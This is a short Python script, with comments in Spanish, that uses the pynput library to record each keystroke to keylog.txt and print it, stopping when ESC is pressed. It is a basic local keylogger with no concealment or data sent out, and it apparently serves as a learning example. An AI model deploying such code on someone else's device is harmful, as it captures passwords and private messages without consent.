from pynput import keyboard

def on_press(key):
    try:
        # Guarda la tecla presionada en un archivo
        with open("keylog.txt", "a") as f:
            print(key.char)
            f.write(str(key.char))
    except AttributeError:
        # Si se presiona ESC, detener el listener
        if key == keyboard.Key.esc:
            return False

# Crear y ejecutar el listener
with keyboard.Listener(on_press=on_press) as listener:
    listener.join()
